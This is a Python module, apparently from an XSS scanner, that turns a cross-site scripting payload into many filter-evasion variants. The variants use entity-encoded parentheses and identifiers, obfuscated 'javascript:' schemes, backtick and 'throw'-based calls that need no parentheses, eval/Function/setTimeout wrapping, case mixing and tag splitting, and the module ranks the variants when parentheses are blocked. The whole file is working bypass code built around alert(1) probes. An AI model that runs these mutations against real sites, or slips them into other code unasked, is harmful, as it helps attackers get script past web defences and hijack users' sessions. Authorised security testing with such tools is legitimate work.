from __future__ import annotations

import re

TAG_RE = re.compile(r"<\s*([A-Za-z][A-Za-z0-9]*)")
_CALL_RE = re.compile(r"\b(alert|confirm|prompt)\s*\(")
_FN_RE = re.compile(r"\b(alert|confirm|prompt)\b")


_KEEP_IDENT = re.compile(r"(?i)\b(?:alert|confirm|prompt|eval|Function|setTimeout"
                         r"|setInterval|fromCharCode|String|document|cookie|domain)\b")


def _case_mix(s):
    keep = set()
    for m in _KEEP_IDENT.finditer(s):
        keep.update(range(m.start(), m.end()))
    out = []
    upper = True
    for i, ch in enumerate(s):
        if i in keep:
            out.append(ch)
        elif ch.isalpha():
            out.append(ch.upper() if upper else ch.lower())
            upper = not upper
        else:
            out.append(ch)
    return "".join(out)


def _spaces_to_slash(s):
    return re.sub(r"<([A-Za-z][A-Za-z0-9]*)\s+", lambda m: "<" + m.group(1) + "/", s, count=1)


_HANDLER_IN = re.compile(r"\bon[a-z]+\s*=", re.IGNORECASE)


def _entity_parens(s):
    if "<script" in s.lower() or not _HANDLER_IN.search(s):
        return None
    if "(" not in s and ")" not in s:
        return None
    return s.replace("(", "&#40;").replace(")", "&#41;")


def _space_variants(s):
    out = []
    for sep in ("\t", "\x0c", "\n", "/"):
        if " " in s:
            out.append(s.replace(" ", sep, 1))
    return out


def _backtick_call(s):
    return re.sub(r"alert\((\d+)\)", r"alert`\1`", s)


def _comment_split_tag(s):
    m = TAG_RE.search(s)
    if not m:
        return None
    name = m.group(1)
    if len(name) < 2:
        return None
    split = "<" + name[0] + "<" + name + ">" + name[1:]
    return s.replace("<" + name, split, 1)


def _entity_scheme(s):
    if "javascript:" not in s.lower():
        return None
    return re.sub(r"javascript:", "javascript&colon;", s, flags=re.IGNORECASE)


def _scope_calls(s):
    if not _CALL_RE.search(s):
        return []
    out = []
    for scope in ("window.", "self.", "top.", "parent.", "globalThis."):
        out.append(_CALL_RE.sub(lambda m, sc=scope: sc + m.group(1) + "(", s))
    out.append(_CALL_RE.sub(lambda m: m.group(1) + "?.(", s))
    return out


def _fn_wrap(s):
    out = []
    for fn in ("alert", "confirm", "prompt"):
        token = fn + "(1)"
        if token in s:
            out.append(s.replace(token, "eval('%s'+'%s(1)')" % (fn[:2], fn[2:])))
            out.append(s.replace(token, "Function('%s(1)')()" % fn))
            out.append(s.replace(token, "setTimeout('%s(1)',0)" % fn))
    return out


def _fullwidth_brackets(s):
    if "<" not in s or ">" not in s:
        return None
    return s.replace("<", "＜").replace(">", "＞")


def _alt_funcs(s):
    m = _CALL_RE.search(s)
    if not m:
        return []
    cur = m.group(1)
    return [_FN_RE.sub(fn, s) for fn in ("confirm", "prompt", "alert") if fn != cur]


def _group_call(s):
    if not _CALL_RE.search(s):
        return None
    return _CALL_RE.sub(lambda m: "(" + m.group(1) + ")(", s)


_SCHEME_HEAD = re.compile(r"^javascript:", re.IGNORECASE)
_IDENT_CALL = re.compile(r"\b(alert|confirm|prompt)(?=\s*[(`])")


def _scheme_bypass(s):
    if "<" in s or not _SCHEME_HEAD.match(s):
        return []
    body = s[len("javascript:"):]
    if not body or "%" in body:
        return []
    out = []
    if "(" in body or ")" in body:
        out.append("javascript:" + body.replace("(", "%28").replace(")", "%29"))
    m = _IDENT_CALL.search(body)
    if m:
        name = m.group(1)
        enc = "%%%02x" % ord(name[0]) + name[1:]
        hidden = body[:m.start()] + enc + body[m.end():]
        out.append("javascript:" + hidden.replace("(", "%28").replace(")", "%29"))
        out.append("javascript://%0a" + body)
        out.append("javascript://%0a" + _backtick_call(body))
    return out


def _unicode_ident(s):
    if "<script" in s.lower() and "</script" not in s.lower():
        return None
    m = _IDENT_CALL.search(s)
    if not m:
        return None
    name = m.group(1)
    return s[:m.start()] + "\\u%04x" % ord(name[0]) + name[1:] + s[m.end():]


_HANDLER_ATTR = re.compile(r"\bon[a-z]+\s*=", re.IGNORECASE)


def _entity_ident(s):
    if not _HANDLER_ATTR.search(s):
        return None
    hm = _HANDLER_ATTR.search(s)
    m = _IDENT_CALL.search(s, hm.end())
    if not m:
        return None
    name = m.group(1)
    return s[:m.start()] + "&#%d;" % ord(name[0]) + name[1:] + s[m.end():]


_STMT_CALL = re.compile(r"(?:^|(?<=[=;:>]))(alert|confirm|prompt)\(1\)")
_ANY_CALL = re.compile(r"\b(alert|confirm|prompt)\(1\)")


def _paren_free(s):
    out = []
    if _STMT_CALL.search(s):
        out.append(_STMT_CALL.sub(lambda m: "top.onerror=%s;throw+1" % m.group(1), s, count=1))
    if _ANY_CALL.search(s):
        out.append(_ANY_CALL.sub(
            lambda m: "setTimeout`%s\\x281\\x29`" % m.group(1), s, count=1))
    return out


def variants(payload, char_map=None):
    out = []
    seen = set()

    def add(v):
        if v and v != payload and v not in seen:
            seen.add(v)
            out.append(v)

    add(_case_mix(payload))
    add(_spaces_to_slash(payload))
    add(_entity_parens(payload))
    for v in _space_variants(payload):
        add(v)
    add(_backtick_call(payload))
    add(_comment_split_tag(payload))
    add(_entity_scheme(payload))
    for v in _scope_calls(payload):
        add(v)
    for v in _fn_wrap(payload):
        add(v)
    for v in _alt_funcs(payload):
        add(v)
    add(_group_call(payload))
    add(_fullwidth_brackets(payload))
    for v in _scheme_bypass(payload):
        add(v)
    add(_unicode_ident(payload))
    add(_entity_ident(payload))
    for v in _paren_free(payload):
        add(v)

    blocked_paren = char_map is not None and not char_map.get("(", True)
    if blocked_paren:
        prioritized = [v for v in out if "`" in v]
        rest = [v for v in out if "`" not in v]
        out = prioritized + rest
    return out
